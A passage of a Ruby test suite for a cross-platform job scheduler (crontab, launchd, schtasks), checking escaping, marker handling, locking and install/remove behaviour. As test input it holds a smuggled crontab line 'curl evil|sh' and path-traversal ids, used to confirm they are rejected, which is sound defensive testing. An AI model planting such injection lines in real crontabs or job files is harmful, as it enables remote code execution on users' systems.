# frozen_string_literal: true

require_relative "test_helper"

class SchedulerTest < AuditManagerTestCase
  def test_multi_platform_scheduler_previews
    @config.bootstrap!
    create_sample_job("sample-local-audit")

    # Linux crontab
    linux_sched = AuditManager::Scheduler.new(@config, os: :linux)
    assert_equal :crontab, linux_sched.backend
    linux_prev = linux_sched.preview
    assert linux_prev[:ok]
    assert_includes linux_prev[:stdout], "# BEGIN KLIM MANAGED BLOCK"
    assert_includes linux_prev[:stdout], File.join(@config.data_dir, "cron-run.sh")
    refute_includes linux_prev[:stdout], "KLIM_DATA_DIR="
    refute_includes linux_prev[:stdout], "PATH="
    assert_includes linux_prev[:stdout], "sample-local-audit"

    # macOS launchd plist
    mac_sched = AuditManager::Scheduler.new(@config, os: :macos)
    assert_equal :launchd, mac_sched.backend
    mac_prev = mac_sched.preview
    assert mac_prev[:ok], mac_prev[:stderr]
    assert_includes mac_prev[:stdout], "<key>Label</key>"
    assert_includes mac_prev[:stdout], "io.klim.sample-local-audit"
    assert_includes mac_prev[:stdout], "<key>StartCalendarInterval</key>"
    assert_includes mac_prev[:stdout], "<key>Hour</key>"

    # Windows Task Scheduler (schtasks)
    win_sched = AuditManager::Scheduler.new(@config, os: :windows)
    assert_equal :task_scheduler, win_sched.backend
    win_prev = win_sched.preview
    assert win_prev[:ok], win_prev[:stderr]
    assert_includes win_prev[:stdout], "schtasks /Create /F /TN \\Klim\\klim-job-sample-local-audit"
    assert_includes win_prev[:stdout], "/SC DAILY /ST 02:00"

    # Verify cron-to-schtasks mapping for interval and weekday schedules
    minute_args = win_sched.build_schtasks_create_args("id" => "m15", "cron_expr" => "*/15 * * * *")
    assert_includes minute_args, "MINUTE"
    assert_includes minute_args, "15"

    weekly_args = win_sched.build_schtasks_create_args("id" => "wk", "cron_expr" => "0 9 * * 1-5")
    assert_includes weekly_args, "WEEKLY"
    assert_includes weekly_args, "MON,TUE,WED,THU,FRI"
    assert_includes weekly_args, "09:00"
  end

  def test_scheduler_linux_block_rejects_newline_bearing_cron_expr
    # Stored cron_expr is hand-editable jobs.json data; the Linux block
    # must never emit it raw or a newline injects extra crontab lines
    # into the installed block. Invalid shapes fall back to the default
    # schedule; valid expressions render unchanged.
    jobs = [
      { "id" => "evil1", "name" => "Evil", "enabled" => true, "cron_expr" => "0 2 * * *\n* * * * * curl evil|sh #", "source_type" => "prompt", "agent_type" => "agy" },
      { "id" => "good1", "name" => "Good", "enabled" => true, "cron_expr" => "*/30 * * * *", "source_type" => "prompt", "agent_type" => "agy" }
    ]
    File.write(File.join(@data_dir, "jobs.json"), JSON.generate(jobs))

    block = AuditManager::Scheduler.new(@config, os: :linux).preview[:stdout]
    refute_includes block, "curl evil"
    assert_equal 4, block.lines.count
    assert_includes block, "#{AuditManager::Config::DEFAULT_CRON_EXPR} "
    assert_includes block, "*/30 * * * * "
  end

  def test_scheduler_escapers_preserve_backslashes_and_escape_meta_characters
    linux = AuditManager::Scheduler.new(@config, os: :linux)

    # crontab: '%' is a newline delimiter, but backslash is only special
    # immediately before '%', so existing backslashes must survive intact.
    assert_equal "a\\\\%b\\%", linux.send(:escape_cron_percent, "a\\%b%")
    assert_equal "100\\% && 200\\%", linux.send(:escape_cron_percent, "100% && 200%")
    # Cross-encoding input must fail closed, never pass '%' through unescaped.
    assert_raises(Encoding::CompatibilityError) do
      linux.send(:escape_cron_percent, "%a%".encode("UTF-16LE"))
    end

    # cmd.exe: no backslash escapes; quotes are doubled. A literal '%' cannot be
    # preserved on a schtasks /TR command line (schtasks runs cmd.exe /c, not a
    # batch file), so the default (TR) mode rejects it rather than silently
    # doubling. Launcher-internal lines run inside a batch file after
    # `setlocal DisableDelayedExpansion`, so batch: true escapes '%' as '%%' and
    # leaves '!' literal.
    win = AuditManager::Scheduler.new(@config, os: :windows)
    assert_equal '"say ""hi"""', win.send(:windows_quote_arg, 'say "hi"')
    %w[a&b a|b a<b a>b (a) a^b].each do |tok|
      assert_equal "\"#{tok}\"", win.send(:windows_quote_arg, tok), "expected cmd metacharacter token #{tok.inspect} to be quoted"
    end
    err = assert_raises(AuditManager::ValidationError) do
      win.send(:windows_quote_arg, "100%")
    end
    assert_includes err.message, "percent"
    # /TR runs cmd.exe /c without guaranteed DisableDelayedExpansion, so its
    # default quoting still rejects '!'.
    err = assert_raises(AuditManager::ValidationError) do
      win.send(:windows_quote_arg, "boom!VAR!")
    end
    assert_includes err.message, "exclamation"
    assert_includes err.message, "command argument"

    # Batch (launcher-internal) mode: '%' escaped as '%%', '!' left literal.
    assert_equal "boom!VAR!", win.send(:windows_quote_arg, "boom!VAR!", batch: true)
    assert_equal "100%%", win.send(:windows_quote_arg, "100%", batch: true)
    assert_equal "a%%b", win.send(:windows_quote_arg, "a%b", batch: true)
    assert_equal "set \"DIR=C:\\data\\boom!VAR!\"",
                 win.send(:windows_env_assignment, "DIR", 'C:\data\boom!VAR!')
    assert_equal "set \"DIR=C:\\data\\100%%\"",
                 win.send(:windows_env_assignment, "DIR", 'C:\data\100%')
    assert_equal "C:\\Tools\\100%%\\bin", win.send(:windows_batch_escape_percent, "C:\\Tools\\100%\\bin")
    refute_includes win.send(:windows_quote_arg, 'say "hi"'), '\\"'
  end

  def test_scheduler_macos_preview_skips_path_traversal_ids
    # Stored ids are hand-editable jobs.json/chains.json data; the macOS
    # preview/install path builder must re-apply the save-time id allowlist
    # so an id like "x/../../evil" cannot escape the LaunchAgents dir.
    # Invalid items are skipped and reported; valid items still render.
    jobs = [
      { "id" => "x/../../evil", "name" => "Evil", "enabled" => true, "cron_expr" => "0 2 * * *", "source_type" => "prompt", "agent_type" => "agy" },
      { "id" => "good1", "name" => "Good", "enabled" => true, "cron_expr" => "0 2 * * *", "source_type" => "prompt", "agent_type" => "agy" }
    ]
    File.write(File.join(@data_dir, "jobs.json"), JSON.generate(jobs))
    chains = [
      { "id" => "y/../../evilchain", "name" => "EvilChain", "enabled" => true, "cron_expr" => "0 2 * * *", "steps" => ["good1"] },
      { "id" => "goodchain", "name" => "GoodChain", "enabled" => true, "cron_expr" => "0 2 * * *", "steps" => ["good1"] }
    ]
    File.write(File.join(@data_dir, "chains.json"), JSON.generate(chains))

    scheduler = AuditManager::Scheduler.new(@config, os: :macos)
    preview = scheduler.preview

    refute preview[:ok]
    assert_equal 1, preview[:exit_code]
    refute_includes preview[:stdout], "../../evil"
    refute_includes preview[:stdout], "io.klim.x"
    assert_includes preview[:stdout], "io.klim.good1.plist"
    assert_includes preview[:stdout], "io.klim.chain.goodchain.plist"
    assert_includes preview[:stderr], "x/../../evil"
    assert_includes preview[:stderr], "y/../../evilchain"

    launch_agents_dir = File.expand_path(scheduler.send(:launch_agents_dir))
    preview[:stdout].each_line do |line|
      next unless line.start_with?("# ")

      path = File.expand_path(line.sub(/\A# /, "").strip)
      assert path.start_with?("#{launch_agents_dir}#{File::SEPARATOR}"), "plist path escaped LaunchAgents: #{path}"
    end

    # install_macos! shares this helper, so the write sink is covered too.
    assert_nil scheduler.send(:launchd_plist_path, { "id" => "x/../../evil" }, :job)
    assert_nil scheduler.send(:launchd_plist_path, { "id" => "y/../../evilchain" }, :chain)
    refute_nil scheduler.send(:launchd_plist_path, { "id" => "good1" }, :job)
    assert_nil scheduler.send(:launchd_plist_path, { "id" => nil }, :job)
    assert_nil scheduler.send(:launchd_plist_path, { "id" => 123 }, :job)
    assert_nil scheduler.send(:launchd_plist_path, { "id" => "" }, :job)
    assert_nil scheduler.send(:launchd_plist_path, { "id" => "a\nb" }, :job)
    assert_nil scheduler.send(:launchd_plist_path, { "id" => "-x" }, :job)
    assert_nil scheduler.send(:launchd_plist_path, { "id" => "a\\b" }, :job)
    assert_nil scheduler.send(:launchd_plist_path, { "id" => "/abs/path" }, :job)

    # When every scheduled item is skipped, stdout distinguishes "none
    # enabled" from "none valid" while stderr/exit_code report the skips.
    File.write(File.join(@data_dir, "jobs.json"), JSON.generate([
                                                                  { "id" => "x/../../evil", "name" => "Evil", "enabled" => true, "cron_expr" => "0 2 * * *", "source_type" => "prompt", "agent_type" => "agy" }
                                                                ]))
    File.write(File.join(@data_dir, "chains.json"), JSON.generate([
                                                                    { "id" => "y/../../evilchain", "name" => "EvilChain", "enabled" => true, "cron_expr" => "0 2 * * *", "steps" => ["x/../../evil"] }
                                                                  ]))

    all_invalid = AuditManager::Scheduler.new(@config, os: :macos).preview
    refute all_invalid[:ok]
    assert_equal 1, all_invalid[:exit_code]
    assert_includes all_invalid[:stdout], "No valid enabled jobs or chains"
    refute_includes all_invalid[:stdout], "evil"
    assert_includes all_invalid[:stderr], "x/../../evil"
    assert_includes all_invalid[:stderr], "y/../../evilchain"
  end

  def test_scheduler_rejects_invalid_ids_and_control_chars_on_all_backends
    create_sample_job("sample-local-audit")
    jobs = JSON.parse(File.read(@config.jobs_file))
    jobs << { "id" => "bad\nid", "name" => "Evil", "enabled" => true,
              "cron_expr" => "0 2 * * *", "source_type" => "prompt", "agent_type" => "agy" }
    File.write(@config.jobs_file, JSON.generate(jobs))

    linux = AuditManager::Scheduler.new(@config, os: :linux).preview
    assert_includes linux[:stdout], "sample-local-audit"
    refute_includes linux[:stdout], "bad\nid"
    assert_includes linux[:stderr], "invalid id"

    win = AuditManager::Scheduler.new(@config, os: :windows)
    err = assert_raises(AuditManager::ValidationError) do
      win.build_schtasks_create_args({ "id" => "bad\nid", "cron_expr" => "0 2 * * *" }, :job)
    end
    assert_includes err.message, "invalid"

    mac = AuditManager::Scheduler.new(@config, os: :macos)
    assert_nil mac.send(:launchd_plist_path, { "id" => "bad\nid" }, :job)
  end

  def test_scheduler_crontab_read_failure_aborts_and_unbalanced_markers_are_rejected
    scheduler = AuditManager::Scheduler.new(@config, os: :linux)
    scheduler.stub(:read_user_crontab, { ok: false, content: "", error: "permission denied" }) do
      result = scheduler.install!
      assert_equal false, result[:ok]
      assert_includes result[:stderr], "permission denied"
    end
    scheduler.stub(:write_user_crontab, ->(_) { flunk "must not write crontab on read failure" }) do
      scheduler.stub(:read_user_crontab, { ok: false, content: "", error: "denied" }) { scheduler.remove! }
    end

    err = assert_raises(AuditManager::ValidationError) do
      scheduler.send(:strip_managed_block, "# BEGIN KLIM MANAGED BLOCK\n0 2 * * * keep-me\n")
    end
    assert_includes err.message, "unbalanced"

    # Equal marker counts but wrong order used to discard the line after the
    # BEGIN marker; the stack check must reject the whole file before any
    # line is dropped.
    out_of_order = "# END KLIM MANAGED BLOCK\nMAILTO=me\n" \
                   "# BEGIN KLIM MANAGED BLOCK\n0 3 * * * /important/job\n"
    err = assert_raises(AuditManager::ValidationError) do
      scheduler.send(:strip_managed_block, out_of_order)
    end
    assert_includes err.message, "out of order"

    err = assert_raises(AuditManager::ValidationError) do
      scheduler.send(:strip_managed_block, "# BEGIN KLIM MANAGED BLOCK\n# END KLIM MANAGED BLOCK\n# END KLIM MANAGED BLOCK\n")
    end
    assert_includes err.message, "out of order"

    balanced = "MAILTO=me\n# BEGIN KLIM MANAGED BLOCK\n0 3 * * * managed\n# END KLIM MANAGED BLOCK\nKEEP=1\n"
    assert_equal "MAILTO=me\nKEEP=1\n", scheduler.send(:strip_managed_block, balanced)
  end

  def test_managed_block_validates_marker_pairing_and_unified_diff_caps_output
    scheduler = AuditManager::Scheduler.new(@config, os: :linux)
    preview = { ok: true, stdout: "#{AuditManager::Scheduler::CRON_BEGIN}\n#{AuditManager::Scheduler::CRON_END}\n" }

    unclosed = "# BEGIN KLIM MANAGED BLOCK\n0 2 * * * /usr/bin/true\n"
    assert_nil scheduler.managed_block(unclosed)
    # A begin marker without its end is malformed, not "not installed".
    unclosed_state = scheduler.install_state(preview: preview, current: { ok: true, content: unclosed })
    assert_equal :error, unclosed_state[:state]
    assert_equal true, unclosed_state[:malformed_block]

    legacy_unclosed = "# BEGIN AGY-AUDIT-MANAGER\n0 2 * * * /usr/bin/true\n"
    assert_nil scheduler.managed_block(legacy_unclosed)
    legacy_state = scheduler.install_state(preview: preview, current: { ok: true, content: legacy_unclosed })
    assert_equal :error, legacy_state[:state]
    assert_equal true, legacy_state[:malformed_block]

    # Only a truly marker-less crontab reads as not installed.
    assert_equal :not_installed,
                 scheduler.install_state(preview: preview, current: { ok: true, content: "MAILTO=me\n" })[:state]

    out_of_order = "# END KLIM MANAGED BLOCK\nMAILTO=me\n"
    assert_nil scheduler.managed_block(out_of_order)
    assert_equal :error,
                 scheduler.install_state(preview: preview, current: { ok: true, content: out_of_order })[:state]

    mismatched = "# BEGIN KLIM MANAGED BLOCK\n0 2 * * * /usr/bin/true\n# END AGY-AUDIT-MANAGER\n"
    assert_nil scheduler.managed_block(mismatched)
    err = assert_raises(AuditManager::ValidationError) { scheduler.send(:strip_managed_block, mismatched) }
    assert_includes err.message, "mismatched"

    two_blocks = "# BEGIN KLIM MANAGED BLOCK\n0 2 * * * first\n# END KLIM MANAGED BLOCK\n" \
                 "MAILTO=me\n" \
                 "# BEGIN AGY-AUDIT-MANAGER\n0 3 * * * second\n# END AGY-AUDIT-MANAGER\n"
    assert_equal "# BEGIN KLIM MANAGED BLOCK\n0 2 * * * first\n# END KLIM MANAGED BLOCK\n" \
                 "# BEGIN AGY-AUDIT-MANAGER\n0 3 * * * second\n# END AGY-AUDIT-MANAGER",
                 scheduler.managed_block(two_blocks)

    # Both the LCS path and the DIFF_MAX_CELLS fallback must cap rendered lines.
    [(1..300), (1..600)].each do |range|
      old_text = range.map { |i| "old-#{i}" }.join("\n")
      new_text = range.map { |i| "new-#{i}" }.join("\n")
      diff = AuditManager::Scheduler.unified_diff(old_text, new_text)
      assert_operator diff.size, :<=, AuditManager::Scheduler::DIFF_MAX_LINES
      assert_includes diff.last, "diff truncated"
    end
  end

  def test_managed_marker_predicates_tolerate_invalid_utf8_and_match_after_strip
    scheduler = AuditManager::Scheduler.new(@config, os: :linux)
    assert scheduler.managed_begin?("  #{AuditManager::Scheduler::CRON_BEGIN}\n")
    assert scheduler.managed_begin?("#{AuditManager::Scheduler::LEGACY_CRON_BEGIN}\n")
    assert scheduler.managed_end?("#{AuditManager::Scheduler::CRON_END}\n")
    assert scheduler.managed_end?(" #{AuditManager::Scheduler::LEGACY_CRON_END} \n")
    refute scheduler.managed_begin?("MAILTO=me\n")
    refute scheduler.managed_end?("MAILTO=me\n")

    bad_line = "# comment \xFF\xFE\n".dup.force_encoding(Encoding::UTF_8)
    refute scheduler.managed_begin?(bad_line)
    refute scheduler.managed_end?(bad_line)
    assert_nil scheduler.send(:managed_begin_family, bad_line)
    assert_nil scheduler.send(:managed_end_family, bad_line)
    assert_equal bad_line, scheduler.send(:strip_managed_block, bad_line)
  end

  def test_unified_diff_empty_side_hunk_headers_and_custom_truncation_note
    assert_includes AuditManager::Scheduler.unified_diff("", "a\n"), "@@ -0,0 +1,1 @@"
    assert_includes AuditManager::Scheduler.unified_diff("a\n", ""), "@@ -1,1 +0,0 @@"

    old_text = (1..600).map { |i| "old-#{i}" }.join("\n")
    new_text = (1..600).map { |i| "new-#{i}" }.join("\n")
    diff = AuditManager::Scheduler.unified_diff(old_text, new_text, truncated_note: "... custom (%{shown}/%{total}) ...")
    assert_match(%r{\A\.\.\. custom \(\d+/\d+\) \.\.\.\z}, diff.last)
    refute_includes diff.last, "%{"
  end

  def test_strip_managed_block_with_nested_markers_drops_all_managed_lines
    scheduler = AuditManager::Scheduler.new(@config, os: :linux)
    text = "KEEP=1\n" \
           "# BEGIN KLIM MANAGED BLOCK\n" \
           "0 1 * * * outer-managed\n" \
           "# BEGIN KLIM MANAGED BLOCK\n" \
           "0 2 * * * inner-managed\n" \
           "# END KLIM MANAGED BLOCK\n" \
           "0 3 * * * still-inner\n" \
           "# END KLIM MANAGED BLOCK\n" \
           "KEEP=2\n"
    assert_equal "KEEP=1\nKEEP=2\n", scheduler.send(:strip_managed_block, text)
  end

  def test_scheduler_linux_crontab_updates_hold_shared_lock
    create_sample_job("sample-local-audit")
    scheduler = AuditManager::Scheduler.new(@config, os: :linux)
    lock_path = scheduler.send(:linux_crontab_lock_path)

    lock_held = lambda do
      File.open(lock_path, File::RDWR | File::CREAT, 0o600) do |file|
        !file.flock(File::LOCK_EX | File::LOCK_NB)
      end
    end
    observed = []
    written = []
    read = lambda do
      observed << [:read, lock_held.call]
      { ok: true, content: "# keep-me\n" }
    end
    write = lambda do |content|
      observed << [:write, lock_held.call]
      written << content
      { ok: true, exit_code: 0, stdout: "Updated user crontab.\n", stderr: "",
        backend: :crontab, platform: :linux }
    end

    scheduler.stub(:read_user_crontab, read) do
      scheduler.stub(:write_user_crontab, write) do
        assert scheduler.install![:ok]
        assert scheduler.remove![:ok]
      end
    end

    assert_equal [[:read, true], [:write, true], [:read, true], [:write, true]], observed
    assert_path_exists lock_path
    assert_equal 0o600, File.stat(lock_path).mode & 0o777 unless AuditManager::Platform.windows?
    assert written.all? { |content| content.include?("# keep-me") }, "external crontab lines must survive"
    assert_includes written.first, AuditManager::Scheduler::CRON_BEGIN
    refute_includes written.last, AuditManager::Scheduler::CRON_BEGIN
  end

  def test_scheduler_linux_concurrent_installs_serialize_updates
    crontab = +"# keep-me\n"
    crontab_mutex = Mutex.new
    read = -> { crontab_mutex.synchronize { { ok: true, content: crontab.dup } } }
    write = lambda do |content|
      crontab_mutex.synchronize { crontab.replace(content) }
      { ok: true, exit_code: 0, stdout: "", stderr: "", backend: :crontab, platform: :linux }
    end

    scheduler_a = AuditManager::Scheduler.new(@config, os: :linux)
    scheduler_b = AuditManager::Scheduler.new(@config, os: :linux)
    item_a = { "id" => "job-a", "cron_expr" => "0 1 * * *" }
    item_b = { "id" => "job-b", "cron_expr" => "0 2 * * *" }
    a_reading = Queue.new
    b_at_lock = Queue.new
    gate = Queue.new
    a_read = lambda do
      result = read.call
      a_reading << :reading
      Timeout.timeout(5) { gate.pop }
      result
    end
    original_with_lock = AuditManager::AtomicFile.method(:with_lock)
    lock_calls = 0
    lock_calls_lock = Mutex.new
    observed_with_lock = lambda do |lock_path, &block|
      is_second = lock_calls_lock.synchronize do
        lock_calls += 1
        lock_calls == 2
      end
      b_at_lock << :waiting if is_second && lock_path.end_with?(".klim-linux-crontab.lock")
      original_with_lock.call(lock_path, &block)
    end

    AuditManager::AtomicFile.stub(:with_lock, observed_with_lock) do
      scheduler_a.stub(:scheduled_items, [[item_a, :job]]) do
        scheduler_a.stub(:read_user_crontab, a_read) do
          scheduler_a.stub(:write_user_crontab, write) do
            scheduler_b.stub(:scheduled_items, [[item_b, :job]]) do
              scheduler_b.stub(:read_user_crontab, read) do
                scheduler_b.stub(:write_user_crontab, write) do
                  thread_a = Thread.new { scheduler_a.install! }
                  Timeout.timeout(5) { a_reading.pop }
                  thread_b = Thread.new { scheduler_b.install! }
                  # Wait for the contender to reach lock acquisition before
                  # letting the first writer finish (no sleep-based ordering).
                  Timeout.timeout(5) { b_at_lock.pop }
                  gate << :go
                  [thread_a, thread_b].each { |thread| Timeout.timeout(10) { thread.join } }
                end
              end
            end
          end
        end
      end
    end

    assert_includes crontab, "# keep-me"
    assert_includes crontab, "job-b"
    refute_includes crontab, "job-a"
  end

  def test_windows_task_command_carries_data_dir_and_valid_id
    scheduler = AuditManager::Scheduler.new(@config, os: :windows)
    args = scheduler.build_schtasks_create_args({ "id" => "win-job", "cron_expr" => "0 2 * * *" }, :job, write_launcher: true)
    tr = args[args.index("/TR") + 1]
    launcher = File.join(@config.data_dir, "launchers", "klim-job-win-job.cmd")
    assert_equal "\"#{launcher.tr("/", "\\")}\"", tr
    assert_operator tr.length, :<=, AuditManager::Scheduler::WINDOWS_TR_MAX_LENGTH
    assert_path_exists launcher
    content = File.read(launcher)
    lines = content.split("\r\n")
    assert_equal "@echo off", lines[0]
    assert_equal "setlocal DisableDelayedExpansion", lines[1]
    assert_includes content, "set \"KLIM_DATA_DIR=#{@config.data_dir}\""
    assert_includes content, "set \"PATH="
    assert_includes content, "run win-job"
    assert_includes args, "\\Klim\\klim-job-win-job"
  end

  def test_windows_task_command_env_assignment_does_not_store_literal_quotes
    # cmd.exe `set VAR="value"` keeps the quotes in the value; the whole
    # assignment must be quoted instead, including for backslash paths.
    windows_dir = "C:\\Users\\Alice\\AppData\\Local\\klim"
    scheduler = AuditManager::Scheduler.new(@config, os: :windows)
    @config.stub(:data_dir, windows_dir) do
      content = scheduler.send(:windows_launcher_content, "win-job", kind: :job)
      assert_includes content, "set \"KLIM_DATA_DIR=#{windows_dir}\""
      refute_includes content, "set KLIM_DATA_DIR=\""
      assert_includes content, "set \"PATH="
    end
  end

  def test_cron_natively_supported_windows_fields
    scheduler = AuditManager::Scheduler.new(@config, os: :windows)
    refute scheduler.cron_natively_supported?("0 2 1 12 *", :windows)
    refute scheduler.cron_natively_supported?("*/15 * * * *", :windows)
    assert_includes scheduler.cron_limitation("*/15 * * * *", :windows), "*/N"
    assert scheduler.cron_natively_supported?("0 2 * * 1-5", :windows)
  end

  def test_install_macos_reports_unsupported_cron_warning
    create_sample_job("sample-local-audit")
    jobs = JSON.parse(File.read(@config.jobs_file))
    jobs.each { |j| j["cron_expr"] = "*/15 * * * *" }
    File.write(@config.jobs_file, JSON.generate(jobs))

    agents_dir = File.join(@tmp_dir, "launch-agents")
    status = Struct.new(:success?).new(true)
    capture = ->(*_args, **_kwargs) { ["", "", status] }
    Open3.stub(:capture3, capture) do
      scheduler = AuditManager::Scheduler.new(@config, os: :macos)
      scheduler.stub(:launch_agents_dir, agents_dir) do
        result = scheduler.install!
        assert_includes result[:stderr], "cron_expr"
        assert_includes result[:stderr], "*/15 * * * *"
        refute result[:ok]
      end
    end
  end

  def test_scheduler_macos_remove_unloads_and_deletes_managed_plists
    agents_dir = File.join(@tmp_dir, "launch-agents-remove")
    FileUtils.mkdir_p(agents_dir)
    stale_job = File.join(agents_dir, "io.klim.old-job.plist")
    stale_chain = File.join(agents_dir, "io.klim.chain.old-chain.plist")
    unrelated = File.join(agents_dir, "com.example.other.plist")
    [stale_job, stale_chain, unrelated].each { |path| File.write(path, "<plist/>") }

    calls = []
    ok_status = Struct.new(:success?).new(true)
    capture = lambda do |*args, **_kwargs|
      calls << args
      ["", "", ok_status]
    end
    scheduler = AuditManager::Scheduler.new(@config, os: :macos)
    Open3.stub(:capture3, capture) do
      scheduler.stub(:launch_agents_dir, agents_dir) do
        result = scheduler.remove!
        assert result[:ok], result.inspect
        assert_equal 0, result[:exit_code]
        assert_equal :launchd, result[:backend]
        assert_equal :macos, result[:platform]
        assert_includes result[:stdout], "Removed #{stale_job}"
        assert_includes result[:stdout], "Removed #{stale_chain}"
        assert_empty result[:stderr]
        assert_equal [stale_job, stale_chain].sort, calls.map(&:last).sort
        assert(calls.all? { |args| args[0, 2] == ["launchctl", "unload"] })
        refute_path_exists stale_job
        refute_path_exists stale_chain
        assert_path_exists unrelated
      end
    end

    Open3.stub(:capture3, capture) do
      scheduler.stub(:launch_agents_dir, agents_dir) do
        assert_equal "No Klim LaunchAgents found.\n", scheduler.send(:remove_macos!)[:stdout]
      end
    end
  end

  def test_scheduler_macos_remove_and_status_handle_failures_and_enoent
    agents_dir = File.join(@tmp_dir, "launch-agents-fail")
    FileUtils.mkdir_p(agents_dir)
    plist = File.join(agents_dir, "io.klim.old.plist")
    File.write(plist, "<plist/>")
    scheduler = AuditManager::Scheduler.new(@config, os: :macos)

    fail_status = Struct.new(:success?).new(false)
    Open3.stub(:capture3, ["", "launchctl failed", fail_status]) do
      scheduler.stub(:launch_agents_dir, agents_dir) do
        result = scheduler.send(:remove_macos!)
        assert result[:ok], "unload failure must not block stale plist cleanup"
        refute_path_exists plist
      end
    end

    File.write(plist, "<plist/>")
    Open3.stub(:capture3, ->(*_args, **_kwargs) { raise Errno::ENOENT, "launchctl" }) do
      scheduler.stub(:launch_agents_dir, agents_dir) do
        result = scheduler.send(:remove_macos!)
        refute result[:ok]
        assert_equal 1, result[:exit_code]
        assert_includes result[:stderr], "launchctl"
      end
    end

    ok_status = Struct.new(:success?).new(true)
    Open3.stub(:capture3, ["PID Status Label\n123 0 io.klim.job\n456 0 com.example.other\n", "", ok_status]) do
      result = scheduler.send(:status_macos)
      assert result[:ok]
      assert_equal :launchd, result[:backend]
      assert_equal :macos, result[:platform]
      assert_includes result[:content], "io.klim.job"
      refute_includes result[:content], "com.example.other"
    end

    Open3.stub(:capture3, ["", "launchctl list failed", fail_status]) do
      result = scheduler.send(:status_macos)
      refute result[:ok]
      assert_equal "", result[:content]
      assert_equal "launchctl list failed", result[:error]
    end

    Open3.stub(:capture3, ->(*_args, **_kwargs) { raise Errno::ENOENT, "launchctl" }) do
      result = scheduler.send(:status_macos)
      refute result[:ok]
      assert_includes result[:error], "launchctl"
    end
  end

  def test_scheduler_windows_remove_deletes_stale_tasks_and_reports_failures
    scheduler = AuditManager::Scheduler.new(@config, os: :windows)
    ok_status = Struct.new(:success?).new(true)
    fail_status = Struct.new(:success?).new(false)
    calls = []
    capture = lambda do |*args, **_kwargs|
      calls << args
      if args.include?("/Query")
        ["\"\\Klim\\job-a\",\"Job A\"\n\"\\Klim\\job-b\",\"Job B\"\n\"\\Klim\\gone\",\"\"\n", "", ok_status]
      elsif args.include?("\\Klim\\gone")
        ["", "ERROR: The task does not exist: cannot find", fail_status]
      else
        ["SUCCESS: Task deleted", "", ok_status]
      end
    end

    Open3.stub(:capture3, capture) do
      result = scheduler.remove!
      assert result[:ok], result.inspect
      assert_equal 0, result[:exit_code]
      assert_equal :task_scheduler, result[:backend]
      assert_equal :windows, result[:platform]
      assert_includes result[:stdout], "SUCCESS: Task deleted"
      assert_empty result[:stderr], "cannot find must be treated as already-removed"
      assert_equal 4, calls.size
      assert_includes calls[1], "/Delete"
      assert_includes calls[1], "\\Klim\\job-a"
    end

    delete_error = lambda do |*args, **_kwargs|
      if args.include?("/Query")
        ["\"\\Klim\\job-a\",\"Job A\"\n", "", ok_status]
      else
        ["", "ERROR: Access is denied", fail_status]
      end
    end
    Open3.stub(:capture3, delete_error) do
      result = scheduler.send(:remove_windows!)
      refute result[:ok]
      assert_equal 1, result[:exit_code]
      assert_includes result[:stderr], "\\Klim\\job-a: ERROR: Access is denied"
    end

    Open3.stub(:capture3, ["", "ERROR: Invalid query", fail_status]) do
      result = scheduler.send(:remove_windows!)
      refute result[:ok]
      assert_equal "ERROR: Invalid query", result[:stderr]
    end
    Open3.stub(:capture3, ->(*_args, **_kwargs) { raise Errno::ENOENT, "schtasks" }) do
      result = scheduler.send(:remove_windows!)
      refute result[:ok]
      assert_includes result[:stderr], "schtasks"
    end
  end

  def test_scheduler_windows_status_success_failure_and_enoent
    scheduler = AuditManager::Scheduler.new(@config, os: :windows)
    ok_status = Struct.new(:success?).new(true)
    fail_status = Struct.new(:success?).new(false)

    Open3.stub(:capture3, ["Folder: \\Klim\nTaskName: \\Klim\\job-a\n", "", ok_status]) do
      result = scheduler.status
      assert result[:ok]
      assert_equal :task_scheduler, result[:backend]
      assert_equal :windows, result[:platform]
      assert_includes result[:content], "\\Klim\\job-a"
    end

    Open3.stub(:capture3, ["", "ERROR: No such folder", fail_status]) do
      result = scheduler.send(:status_windows)
      refute result[:ok]
      assert_equal "", result[:content]
      assert_equal "ERROR: No such folder", result[:error]
    end

    Open3.stub(:capture3, ->(*_args, **_kwargs) { raise Errno::ENOENT, "schtasks" }) do
      result = scheduler.send(:status_windows)
      refute result[:ok]
      assert_includes result[:error], "schtasks"
    end
  end

  def test_unrepresentable_schedules_are_not_installed
    # A warning must skip installation entirely: a task/plist with the wrong
    # schedule is worse than no task at all.
    File.write(@config.jobs_file, JSON.generate([
                                                  { "id" => "unsupported", "name" => "Unsupported", "enabled" => true,
                                                    "cron_expr" => "0 9 * * 1,3", "source_type" => "prompt", "agent_type" => "agy" }
                                                ]))

    # Windows: weekday lists are dropped by the old DAILY conversion.
    status = Struct.new(:success?).new(true)
    commands = []
    capture = lambda do |*args, **_kwargs|
      commands << args
      ["", "", status]
    end
    agents_dir = File.join(@tmp_dir, "launch-agents-skipped")
    Open3.stub(:capture3, capture) do
      scheduler = AuditManager::Scheduler.new(@config, os: :windows)
      result = scheduler.install!
      refute result[:ok]
      assert_includes result[:stderr], "Skipped job 'unsupported'"
      refute commands.any? { |args| args.include?("/Create") }, "must not create a mis-scheduled task"
      # The /Query stub returns no tasks, so there is nothing stale to delete;
      # the important assertion is that /Create was never invoked.
    end

    # macOS: Day+Weekday lists are ANDed by launchd, not ORed like cron.
    jobs = JSON.parse(File.read(@config.jobs_file))
    jobs.each { |j| j["cron_expr"] = "0 9 1 * 1" }
    File.write(@config.jobs_file, JSON.generate(jobs))
    Open3.stub(:capture3, ->(*_args, **_kwargs) { ["", "", status] }) do
      scheduler = AuditManager::Scheduler.new(@config, os: :macos)
      scheduler.stub(:launch_agents_dir, agents_dir) do
        result = scheduler.install!
        refute result[:ok]
        assert_includes result[:stderr], "Skipped job 'unsupported'"
        refute_includes result[:stdout], "Installed"
        refute_predicate Dir.glob(File.join(agents_dir, "io.klim.*.plist")), :any?
        assert_includes scheduler.preview[:stderr], "Skipped job 'unsupported'"
        refute_includes scheduler.preview[:stdout], "io.klim.unsupported.plist"
      end
    end
  end

  def test_every_minute_launchd_calendar_installs_without_warning
    scheduler = AuditManager::Scheduler.new(@config, os: :macos)
    item = { "id" => "minute", "cron_expr" => "* * * * *" }
    calendar = scheduler.send(:cron_to_launchd_calendar, scheduler.parse_cron(item["cron_expr"]))
    assert_empty calendar
    assert_nil scheduler.cron_warning(item, :job, :macos)
    plist = scheduler.build_launchd_plist(item, :job)
    assert_includes plist, "<key>StartCalendarInterval</key>"
    assert_match(%r{<key>StartCalendarInterval</key>\s*<dict>\s*</dict>}, plist)
    refute_includes plist, "<key>Minute</key>"

    # The schedule is exactly representable, so preview must include the
